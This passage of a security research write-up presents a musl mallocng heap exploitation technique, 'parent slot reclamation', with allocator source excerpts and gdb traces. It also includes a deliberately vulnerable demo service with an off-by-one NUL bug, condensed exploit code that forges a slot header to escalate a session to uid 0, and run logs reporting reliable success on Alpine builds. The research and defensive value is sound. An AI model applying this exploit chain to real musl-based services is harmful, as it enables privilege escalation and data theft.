idx    = off16 / units
q[-4..-1] = 00, idx, off16 & 0xff, off16 >> 8
```

With those values, `base = q − 16·off16 − 16` lands exactly on the parent's real group header, and `off16` falls inside slot `idx` by construction. In notesvc, P's storage starts at page offset 0x030, its slots are 31 units (496 bytes), and `q` is 0x400. So `off16 = 0x3d0 / 16 = 61 = 0x3d`, `idx = 61 / 31 = 1`, and the header is `00 01 3d 00`. The exploit does the same arithmetic:

*exploit.py (condensed)*

```python
q = L["bio"] & ~0xFF                         # 0x430 -> 0x400
off16 = (q - L["parent"]) // 16              # offset in 16-byte units
idx = off16 // PARENT_UNITS                  # parent slot index
forged = bytes([0, idx, off16 & 0xFF, off16 >> 8])
hdr_i, hdr_pgoff = L["hdr_note"]
pos = (q - 4) - (hdr_pgoff + 8)              # position inside note->text
```

*The attack on page offsets 0x220 to 0x450, to scale. Dark blocks are allocated objects, white gaps are spare bytes, brown ticks are 4-byte slot headers and group headers. Only the magenta part at 0x3fc is attacker data the allocator reads.*

![Four snapshots of page offsets 0x220 to 0x450. Before the bug, prof->bio points at the bio at 0x430. After the NUL byte it points at 0x400, right after note 8's forged header. free follows that header to P's real group header and marks P's slot 1 free while group A's ten objects are still live. malloc(480) then returns 0x220, so the new buffer covers group A's header and the session at plus 0x10.](../img/parent-slot-reclamation/attack.png)

### Every check passes because every value is valid

This is what `get_meta()` and `free()` see for `q` = …400:

| Check | What it reads | Why it holds |
|---|---|---|
| `p` is 16-byte aligned | `q` = …400 | the NUL byte cleared the low 8 bits |
| 16-bit offset path | `q[-4]` = 00 | the attacker wrote it |
| `meta->mem == base` | `base` = 0x020: P's header, then P's meta | it's P's real header and P's real meta |
| `index <= last_idx` | 1 ≤ 1 | P has two slots |
| slot not available, not freed | P's masks are both 0 | slot 1 is in use: it holds group A |
| `area->check == ctx.secret` | P's real meta area | nobody touched it |
| offset inside slot `index` | 61, in [31, 62) | true by construction |
| `maplen` bound | `maplen` = 0 | skipped: P is nested |
| `get_nominal_size()` | reserved = 0, then the byte at the slot's end (0x40c) | that byte is a real header's zero byte |

The only forged values are the four header bytes, and all they do is simply choose which real group `get_meta()` lands on.

*gdb, the same checks for a real pointer and for q*

<div class="language-plaintext highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="gp">(gdb)</span> mslot sess
p=0xffffa957c230 hdr: [-4]=0x0 idx=0 reserved=5 off16=0x0
  base=0xffffa957c220 base-&gt;meta=0x18f180b8
  meta 0x18f180b8 prev=0x0 next=0x0 mem=0xffffa957c220 avail=0x00000000 freed=0x00000000 last_idx=9 freeable=1 sc=2 maplen=0 stride=48
   mem==base              ok
   idx&lt;=last_idx          ok
   !avail bit             ok
   !freed bit             ok
   area-&gt;check==secret    ok
   offset in slot         ok

<span class="c1">### inside free(), called from set_bio()</span>
<span class="gp">(gdb)</span> mslot p
p=0xffffa957c400 hdr: [-4]=0x0 <mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">idx=1 reserved=0 off16=0x3d</mark>
  <mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">base=0xffffa957c020</mark> base-&gt;meta=0x18f18040
  meta 0x18f18040 prev=0x0 next=0x0 mem=0xffffa957c020 avail=0x00000000 freed=0x00000000 last_idx=1 freeable=1 sc=15 maplen=0 stride=496
   mem==base              ok
   idx&lt;=last_idx          ok
   !avail bit             ok
   !freed bit             ok
   area-&gt;check==secret    ok
   offset in slot         ok
</code></pre></div></div>

Note the reserved = 5 on the real pointer: the session asked for 32 bytes of a 48-byte slot, so 12 bytes are spare and their count is stored at the end of the slot. The forged header says reserved = 0, which also satisfies `get_nominal_size()`.

### What free() does with it

`free()` simply uses the index to derive the slot: `start = 0x030 + 496 × 1 = 0x220`, which is group A's header, not `q`. It then overwrites the header bytes in front of `q`, which are only the attacker's own note. P was full, so the free goes to `nontrivial_free()`, which marks slot 1 freed and puts P back on `ctx.active[15]`:

*src/malloc/mallocng/free.c, nontrivial_free()*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code>    <span class="kt">uint32_t</span> <span class="n">self</span> <span class="o">=</span> <span class="mi">1u</span><span class="o">&lt;&lt;</span><span class="n">i</span><span class="p">;</span>
    <span class="kt">int</span> <span class="n">sc</span> <span class="o">=</span> <span class="n">g</span><span class="o">-&gt;</span><span class="n">sizeclass</span><span class="p">;</span>
    <span class="kt">uint32_t</span> <span class="n">mask</span> <span class="o">=</span> <span class="n">g</span><span class="o">-&gt;</span><span class="n">freed_mask</span> <span class="o">|</span> <span class="n">g</span><span class="o">-&gt;</span><span class="n">avail_mask</span><span class="p">;</span>

    <span class="k">if</span> <span class="p">(</span><span class="n">mask</span><span class="o">+</span><span class="n">self</span> <span class="o">==</span> <span class="p">(</span><span class="mi">2u</span><span class="o">&lt;&lt;</span><span class="n">g</span><span class="o">-&gt;</span><span class="n">last_idx</span><span class="p">)</span><span class="o">-</span><span class="mi">1</span> <span class="o">&amp;&amp;</span> <span class="n">okay_to_free</span><span class="p">(</span><span class="n">g</span><span class="p">))</span> <span class="p">{</span>
        <span class="p">...</span>
        <span class="k">return</span> <span class="n">free_group</span><span class="p">(</span><span class="n">g</span><span class="p">);</span>
    <span class="p">}</span> <span class="k">else</span> <span class="nf">if</span> <span class="p">(</span><span class="o">!</span><span class="n">mask</span><span class="p">)</span> <span class="p">{</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">sc</span> <span class="o">&lt;</span> <span class="mi">48</span><span class="p">);</span>
        <span class="c1">// might still be active if there were no allocations</span>
        <span class="c1">// after last available slot was taken.</span>
        <span class="k">if</span> <span class="p">(</span><span class="n">ctx</span><span class="p">.</span><span class="n">active</span><span class="p">[</span><span class="n">sc</span><span class="p">]</span> <span class="o">!=</span> <span class="n">g</span><span class="p">)</span> <span class="p">{</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">            <span class="n">queue</span><span class="p">(</span><span class="o">&amp;</span><span class="n">ctx</span><span class="p">.</span><span class="n">active</span><span class="p">[</span><span class="n">sc</span><span class="p">],</span> <span class="n">g</span><span class="p">);</span></mark>
        <span class="p">}</span>
    <span class="p">}</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">a_or</span><span class="p">(</span><span class="o">&amp;</span><span class="n">g</span><span class="o">-&gt;</span><span class="n">freed_mask</span><span class="p">,</span> <span class="n">self</span><span class="p">);</span></mark>
    <span class="k">return</span> <span class="p">(</span><span class="k">struct</span> <span class="n">mapinfo</span><span class="p">){</span> <span class="mi">0</span> <span class="p">};</span>
</code></pre></div></div>

P's slot 0 is still in use (it holds the profile's group), so P itself stays. Nothing is unmapped and nothing looks wrong. The allocator now believes the 496 bytes at 0x220 are free, and the program still holds pointers to 10 live objects inside them.

### Getting the slot back

The freed slot isn't necessarily the next thing `malloc()` hands out (that would be too easy 😜). `try_avail()` serves the head of the list first, and only moves on to another group's freed slots when the head has nothing available:

*src/malloc/mallocng/malloc.c, try_avail()*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code>    <span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="n">m</span> <span class="o">=</span> <span class="o">*</span><span class="n">pm</span><span class="p">;</span>
    <span class="kt">uint32_t</span> <span class="n">first</span><span class="p">;</span>
    <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">m</span><span class="p">)</span> <span class="k">return</span> <span class="mi">0</span><span class="p">;</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="kt">uint32_t</span> <span class="n">mask</span> <span class="o">=</span> <span class="n">m</span><span class="o">-&gt;</span><span class="n">avail_mask</span><span class="p">;</span></mark>
    <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">mask</span><span class="p">)</span> <span class="p">{</span>
        <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">m</span><span class="p">)</span> <span class="k">return</span> <span class="mi">0</span><span class="p">;</span>
        <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">m</span><span class="o">-&gt;</span><span class="n">freed_mask</span><span class="p">)</span> <span class="p">{</span>
            <span class="n">dequeue</span><span class="p">(</span><span class="n">pm</span><span class="p">,</span> <span class="n">m</span><span class="p">);</span>
            <span class="n">m</span> <span class="o">=</span> <span class="o">*</span><span class="n">pm</span><span class="p">;</span>
            <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">m</span><span class="p">)</span> <span class="k">return</span> <span class="mi">0</span><span class="p">;</span>
        <span class="p">}</span> <span class="k">else</span> <span class="p">{</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">            <span class="n">m</span> <span class="o">=</span> <span class="n">m</span><span class="o">-&gt;</span><span class="n">next</span><span class="p">;</span></mark>
            <span class="o">*</span><span class="n">pm</span> <span class="o">=</span> <span class="n">m</span><span class="p">;</span>
        <span class="p">}</span>

        <span class="n">mask</span> <span class="o">=</span> <span class="n">m</span><span class="o">-&gt;</span><span class="n">freed_mask</span><span class="p">;</span>
        <span class="p">...</span>
        <span class="n">mask</span> <span class="o">=</span> <span class="n">activate_group</span><span class="p">(</span><span class="n">m</span><span class="p">);</span>
        <span class="p">...</span>
    <span class="p">}</span>
    <span class="n">first</span> <span class="o">=</span> <span class="n">mask</span><span class="o">&amp;-</span><span class="n">mask</span><span class="p">;</span>
    <span class="n">m</span><span class="o">-&gt;</span><span class="n">avail_mask</span> <span class="o">=</span> <span class="n">mask</span><span class="o">-</span><span class="n">first</span><span class="p">;</span>
    <span class="k">return</span> <span class="n">first</span><span class="p">;</span>
</code></pre></div></div>

In the static build, the head of `ctx.active[15]` is S, which still has an untouched slot, and P sits behind it. So it takes two class-15 allocations:

| | |
|---|---|
| **After `free(q)`** | `ctx.active[15]`: `S · slot 1 at …610 available` → `P · slot 1 at …220 freed` |
| **First `malloc(480)`** | S is the head and has an available slot, so `malloc()` returns …610. |
| **The program frees …610, then calls `malloc(480)` again** | S has nothing available, so `try_avail()` moves the head to P and activates its freed slot. `malloc()` returns …220, on top of group A. |

In Alpine's default dynamic build nothing sits in front of P, and one allocation is enough. For a given binary the number is fixed, so the attacker can simply learn it along with the offsets.

### What we get, and what we don't

**We get**

- **An allocation laid over a whole nested group.** The group's header is at +0x00, and every live object follows at its usual place. In notesvc, the session at +0x10, notes at +0x40, +0x70 and so on, up to +0x1c0. If we choose the buffer's contents, we choose theirs.
- **Overlap across size classes.** The buffer is a class-15 allocation and the victims are class-2 objects. Without the forged free, no class-15 allocation could overlap a live class-2 object ever.
- **Maybe a meta-area pointer.** The buffer starts out holding the nested group's header, a `struct meta *`. If the program ever shows us the buffer before writing it, that's an address inside a meta area. notesvc never prints it, but a minimal test program of that I used read it.
- **No allocator complains.** If your write leaves the nested group's header alone, the program can keep freeing the overlapped objects without an abort.

**We don't get**

- **An arbitrary read or write.** We can only reach the objects that happen to share the nested group.
- **Code execution by itself.** The test program also overwrites a function pointer, but it's a static, non-PIE binary where the target address is known. Of course under PIE we'd need a code address from somewhere else.
- **The secret.** The meta pointer is half of the known route to it (read the first 8 bytes of that page), but the read needs another primitive. I haven't built that chain yet.

In glibc terms, parent slot reclamation fills the role of the poisoned NUL byte, which a one-byte bug turned into overlapping chunks. It's the first stage of an exploit which can be chained with a different technique.

## Where it sits among known mallocng techniques

Well-known mallocng techniques split into the ones that need the secret and the ones that start from a use-after-free:

| Technique | Needs the secret | Also needs | Gives |
|---|---|---|---|
| Fake meta + `dequeue()` unlink | yes | a controlled, page-aligned area at a known address; a free that reaches the fake meta | a mirrored pointer write |
| Fake meta queued into `ctx.active` (mooosl) | yes | the same | `malloc()` returns memory we chose |
| Edit a real header to reach a fake group | yes | a 1 to 2 byte header overwrite, and a fake meta | the same |
| Slot reuse after a use-after-free | no | a use-after-free | overlap with one freed slot |
| **Parent slot reclamation** | **no** | **a shifted pointer, 4 bytes, page offsets** | **an allocation over a whole group of live objects** |

## A worked example: notesvc

This is a small menu-driven notes service to demonstrate this technique. The attacker is the logged-in user `guest` (uid 1000) and talks to it only through the menu on stdin and stdout. The goal is `secret.txt`, which only uid 0 may read. The service never prints an address.

*notesvc.c*

```c
struct session {                 /* who is logged in: 32 bytes */
    char user[16];
    uint32_t uid;
    uint32_t flags;
    uint64_t login_time;
};

struct profile {                 /* user-editable profile: 24 bytes */
    char name[16];
    char *bio;
};

struct note {                    /* 32 bytes */
    uint32_t owner;
    uint32_t len;
    char text[24];
};

static struct session *sess;
static struct profile *prof;
static struct note *notes[MAX_NOTES];
```

### The bug

It's one byte:

*notesvc.c*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="cm">/* Read a line of at most `max` characters into buf. */</span>
<span class="k">static</span> <span class="kt">void</span> <span class="nf">read_str</span><span class="p">(</span><span class="kt">char</span> <span class="o">*</span><span class="n">buf</span><span class="p">,</span> <span class="kt">size_t</span> <span class="n">max</span><span class="p">)</span>
<span class="p">{</span>
    <span class="kt">size_t</span> <span class="n">i</span> <span class="o">=</span> <span class="mi">0</span><span class="p">;</span>
    <span class="kt">char</span> <span class="n">c</span><span class="p">;</span>
    <span class="k">while</span> <span class="p">(</span><span class="n">i</span> <span class="o">&lt;</span> <span class="n">max</span> <span class="o">&amp;&amp;</span> <span class="n">read</span><span class="p">(</span><span class="mi">0</span><span class="p">,</span> <span class="o">&amp;</span><span class="n">c</span><span class="p">,</span> <span class="mi">1</span><span class="p">)</span> <span class="o">==</span> <span class="mi">1</span> <span class="o">&amp;&amp;</span> <span class="n">c</span> <span class="o">!=</span> <span class="sc">'\n'</span><span class="p">)</span>
        <span class="n">buf</span><span class="p">[</span><span class="n">i</span><span class="o">++</span><span class="p">]</span> <span class="o">=</span> <span class="n">c</span><span class="p">;</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">buf</span><span class="p">[</span><span class="n">i</span><span class="p">]</span> <span class="o">=</span> <span class="sc">'\0'</span><span class="p">;</span>                       <span class="cm">/* BUG: i == max writes buf[max] */</span></mark>
<span class="p">}</span>

<span class="k">static</span> <span class="kt">void</span> <span class="nf">set_name</span><span class="p">(</span><span class="kt">void</span><span class="p">)</span>
<span class="p">{</span>
    <span class="n">printf</span><span class="p">(</span><span class="s">"name: "</span><span class="p">);</span>
    <span class="n">read_str</span><span class="p">(</span><span class="n">prof</span><span class="o">-&gt;</span><span class="n">name</span><span class="p">,</span> <span class="k">sizeof</span> <span class="n">prof</span><span class="o">-&gt;</span><span class="n">name</span><span class="p">);</span>
    <span class="n">puts</span><span class="p">(</span><span class="s">"name updated"</span><span class="p">);</span>
<span class="p">}</span>
</code></pre></div></div>

`prof->name` is 16 bytes, directly followed by `prof->bio`. Send exactly 16 characters and the terminator lands on the lowest byte of `bio`. Everything else the exploit uses is normal functionality. Notes hold up to 24 bytes of anything, zero bytes included. "Set bio" frees the old bio and allocates a new one of whatever size we ask for. Reading the secret checks the session's uid:

*notesvc.c (trimmed)*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="k">static</span> <span class="kt">void</span> <span class="nf">new_note</span><span class="p">(</span><span class="kt">void</span><span class="p">)</span>
<span class="p">{</span>
    <span class="p">...</span>
    <span class="kt">long</span> <span class="n">len</span> <span class="o">=</span> <span class="n">read_long</span><span class="p">();</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">len</span> <span class="o">&lt;=</span> <span class="mi">0</span> <span class="o">||</span> <span class="n">len</span> <span class="o">&gt;</span> <span class="p">(</span><span class="kt">long</span><span class="p">)</span><span class="k">sizeof</span> <span class="n">notes</span><span class="p">[</span><span class="n">i</span><span class="p">]</span><span class="o">-&gt;</span><span class="n">text</span><span class="p">)</span> <span class="p">{</span> <span class="n">puts</span><span class="p">(</span><span class="s">"bad length"</span><span class="p">);</span> <span class="k">return</span><span class="p">;</span> <span class="p">}</span>
    <span class="k">struct</span> <span class="n">note</span> <span class="o">*</span><span class="n">n</span> <span class="o">=</span> <span class="n">malloc</span><span class="p">(</span><span class="k">sizeof</span> <span class="o">*</span><span class="n">n</span><span class="p">);</span>
    <span class="n">n</span><span class="o">-&gt;</span><span class="n">owner</span> <span class="o">=</span> <span class="n">sess</span><span class="o">-&gt;</span><span class="n">uid</span><span class="p">;</span>
    <span class="n">n</span><span class="o">-&gt;</span><span class="n">len</span> <span class="o">=</span> <span class="p">(</span><span class="kt">uint32_t</span><span class="p">)</span><span class="n">len</span><span class="p">;</span>
    <span class="n">printf</span><span class="p">(</span><span class="s">"text: "</span><span class="p">);</span>
    <span class="n">read_n</span><span class="p">(</span><span class="n">n</span><span class="o">-&gt;</span><span class="n">text</span><span class="p">,</span> <span class="p">(</span><span class="kt">size_t</span><span class="p">)</span><span class="n">len</span><span class="p">);</span>
    <span class="n">notes</span><span class="p">[</span><span class="n">i</span><span class="p">]</span> <span class="o">=</span> <span class="n">n</span><span class="p">;</span>
    <span class="p">...</span>
<span class="p">}</span>

<span class="k">static</span> <span class="kt">void</span> <span class="nf">set_bio</span><span class="p">(</span><span class="kt">void</span><span class="p">)</span>
<span class="p">{</span>
    <span class="n">printf</span><span class="p">(</span><span class="s">"size: "</span><span class="p">);</span>
    <span class="kt">long</span> <span class="n">n</span> <span class="o">=</span> <span class="n">read_long</span><span class="p">();</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">n</span> <span class="o">&lt;=</span> <span class="mi">0</span> <span class="o">||</span> <span class="n">n</span> <span class="o">&gt;</span> <span class="n">MAX_BIO</span><span class="p">)</span> <span class="p">{</span> <span class="n">puts</span><span class="p">(</span><span class="s">"bad size"</span><span class="p">);</span> <span class="k">return</span><span class="p">;</span> <span class="p">}</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">free</span><span class="p">(</span><span class="n">prof</span><span class="o">-&gt;</span><span class="n">bio</span><span class="p">);</span></mark>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">prof</span><span class="o">-&gt;</span><span class="n">bio</span> <span class="o">=</span> <span class="n">malloc</span><span class="p">((</span><span class="kt">size_t</span><span class="p">)</span><span class="n">n</span><span class="p">);</span></mark>
    <span class="n">bio_size</span> <span class="o">=</span> <span class="p">(</span><span class="kt">size_t</span><span class="p">)</span><span class="n">n</span><span class="p">;</span>
    <span class="n">printf</span><span class="p">(</span><span class="s">"bio: "</span><span class="p">);</span>
    <span class="n">read_n</span><span class="p">(</span><span class="n">prof</span><span class="o">-&gt;</span><span class="n">bio</span><span class="p">,</span> <span class="n">bio_size</span><span class="p">);</span>
    <span class="n">puts</span><span class="p">(</span><span class="s">"bio updated"</span><span class="p">);</span>
<span class="p">}</span>

<span class="k">static</span> <span class="kt">void</span> <span class="nf">read_secret</span><span class="p">(</span><span class="kt">void</span><span class="p">)</span>
<span class="p">{</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="k">if</span> <span class="p">(</span><span class="n">sess</span><span class="o">-&gt;</span><span class="n">uid</span> <span class="o">!=</span> <span class="mi">0</span><span class="p">)</span> <span class="p">{</span> <span class="n">puts</span><span class="p">(</span><span class="s">"permission denied: admin only"</span><span class="p">);</span> <span class="k">return</span><span class="p">;</span> <span class="p">}</span></mark>
    <span class="p">...</span>   <span class="cm">/* open secret.txt and print it */</span>
<span class="p">}</span>

<span class="kt">int</span> <span class="nf">main</span><span class="p">(</span><span class="kt">void</span><span class="p">)</span>
<span class="p">{</span>
    <span class="p">...</span>
    <span class="n">prof</span> <span class="o">=</span> <span class="n">malloc</span><span class="p">(</span><span class="k">sizeof</span> <span class="o">*</span><span class="n">prof</span><span class="p">);</span>
    <span class="p">...</span>
    <span class="n">sess</span> <span class="o">=</span> <span class="n">malloc</span><span class="p">(</span><span class="k">sizeof</span> <span class="o">*</span><span class="n">sess</span><span class="p">);</span>
    <span class="p">...</span>
    <span class="n">strcpy</span><span class="p">(</span><span class="n">sess</span><span class="o">-&gt;</span><span class="n">user</span><span class="p">,</span> <span class="s">"guest"</span><span class="p">);</span>
    <span class="n">sess</span><span class="o">-&gt;</span><span class="n">uid</span> <span class="o">=</span> <span class="mi">1000</span><span class="p">;</span>
</code></pre></div></div>

### The heap we start from

`main()` allocates the profile (24 bytes, class 1) and then the session (32 bytes, class 2), so the session is the first object in group A. The map at the top of this page shows the heap after the our first two steps. Each note is 32 bytes in a 48-byte slot, so note *k* starts at 0x260 + 48*k*, and note 8 at 0x3e0. Its text runs from 0x3e8 to 0x400, which puts `text[20..23]` at exactly `q − 4` = 0x3fc.

These offsets are the same on every run. In the case of a real binary the attacker can learn them from local execution.

### The exploit

`exploit.py` drives the menu. It takes five actions and needs no addresses:

| | |
|---|---|
| **Create nine notes** | With the session they fill group A. Note 8 carries the forged header `00 01 3d 00` in its last four bytes. |
| **Set a 32-byte bio** | Group A is full and P has no room for another group, so mallocng creates S and nests group B in it. The bio lands at 0x430. |
| **Set a 16-character name** | The terminator turns `prof->bio` from …430 into …400. |
| **Set a 480-byte bio, twice** | `set_bio()` calls `free(prof->bio)`, which is `free(q)`. P's slot 1 is freed with the session and nine notes inside. The first new bio comes from S's untouched slot. The second `set_bio()` frees that one, and `malloc(480)` moves on to P and returns 0x220. `read()` then writes the attacker's 480 bytes over group A's header and everything after it. At +0x10, where the session lives, those bytes say `user = "admin"`, `uid = 0`. |
| **Read the secret** | `read_secret()` checks `sess->uid`, which is now 0. |

*exploit.py (condensed)*

```python
LAYOUTS = {
    "static":     dict(parent=0x030, bio=0x430, hdr_note=(8, 0x3e0), bio_sets=2),
    "alpine-dyn": dict(parent=0x9b0, bio=0xbb0, hdr_note=(5, 0xae0), bio_sets=1),
}
PARENT_UNITS = 31       # parent slot size in 16-byte units (496 bytes)
SESSION_IN_BUF = 0x10   # the session sits 16 bytes into the reclaimed parent slot

# 1. nine notes; the one just below q carries the forged header
for i in range(9):
    text = bytearray(b"note %d " % i + b"." * 17)
    if i == hdr_i:
        text[pos:pos + 4] = forged
    new_note(bytes(text))

# 2. a 32-byte bio, which lands in the next nested group
set_bio(b"hello, I am a guest".ljust(32, b" "))

# 3. the bug: 16 name characters, so the NUL lands on prof->bio's low byte
set_name(b"A" * 16)

# 4. free(q) frees the parent slot; 480-byte bios take it back
buf = bytearray(480)
session = b"admin".ljust(16, b"\0") + (0).to_bytes(4, "little") + bytes(12)
buf[SESSION_IN_BUF:SESSION_IN_BUF + len(session)] = session
for k in range(L["bio_sets"]):
    set_bio(bytes(buf))
```

And now the run:

*python3 exploit.py ./notesvc*

<div class="language-plaintext highlighter-rouge"><div class="highlight"><pre class="highlight"><code>[*] connected: notesvc ready. logged in as guest (uid 1000)
[*] before: user=guest uid=1000 name=guest | permission denied: admin only
[1] 9 notes created; note 8 carries forged header 00013d00
[2] 32-byte bio set (page offset 0x430)
[3] name set to 16 chars: NUL byte turns prof-&gt;bio into ...400
[4] free(...400) freed the parent slot holding the live session + 9 notes
[5] 480-byte bio reclaimed it; its contents set user=admin uid=0
[*] after:  <mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">user=admin uid=0</mark> name=AAAAAAAAAAAAAAAA b(\xaf\xff\xff
[*] <mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">SECRET: FLAG{f3a9c1d7e2b84a06}</mark>
</code></pre></div></div>

The odd bytes after `name=` are a side effect of the bug: the name lost its terminator, so printing it runs on into the new bio pointer. That's a heap address leak, but our exploit doesn't need it.

### What it gives us

uid 0 inside the service and whatever that unlocks, which here is the secret. The attack is data-only: no code pointer is touched, no address is needed, and it works the same under PIE and full ASLR.

### On stock Alpine

To make sure none of this is an artefact of my build, I also ran notesvc in an unmodified Alpine Linux 3.25.1 container (musl-1.2.6-r7, GCC 15.2), compiled with Alpine's own toolchain in both of its usual forms: `gcc -O2` (Alpine's default, a dynamic PIE) and `gcc -O2 -static` (a static PIE). The exploit won 100 of 100 runs in each.

In the dynamic build, the first heap groups don't come from `mmap`. The dynamic linker hands the unused tail of the program's data page to `malloc()` through `__malloc_donate()`, and the nesting starts there instead. Only the numbers change:

| | Static builds | Alpine dynamic build |
|---|---|---|
| Where the first groups live | a fresh mmapped page | the unused tail of the program's data page |
| Parent P: header, storage | 0x020, 0x030 | 0x9a0, 0x9b0 |
| 32-byte bio, then q | 0x430, then 0x400 | 0xbb0, then 0xb00 |
| Note holding the forged header | note 8 (0x3e0): `00 01 3d 00` | note 5 (0xae0): `00 00 15 00` |
| 480-byte bios to get the slot back | 2 | 1 |
| Session inside the new buffer | +0x10 | +0x10 |

The exploit takes the layout as an argument. With Alpine's numbers it wins 100 times out of 100, and the static Alpine build needs no change at all, it uses the same numbers as ours.

| Target | notesvc exploit wins |
|---|---|
| musl v1.2.6 repo, debug, static | 100/100 |
| musl v1.2.6 repo, release, static | 100/100 |
| Alpine 3.25.1 aarch64, dynamic PIE | 100/100 |
| Alpine 3.25.1 aarch64, static PIE | 100/100 |

## References

- [DEF CON 2021 Quals: mooosl](https://blog.kylebot.net/2021/05/08/DEFCON-2021-Quals-mooosl/) the fake `struct meta` exploit against mallocng.
- [Pumping Iron on the Musl Heap: Real World CVE-2022-24834 Exploitation on an Alpine mallocng Heap](https://www.nccgroup.com/research-blog/pumping-iron-on-the-musl-heap-real-world-cve-2022-24834-exploitation-on-an-alpine-mallocng-heap/) by NCC Group.
- [Add a safe dequeue integrity check for mallocng](https://openwall.com/lists/musl/2023/09/09/1), Rich Felker's reply in the musl mailing list thread, September 2023.
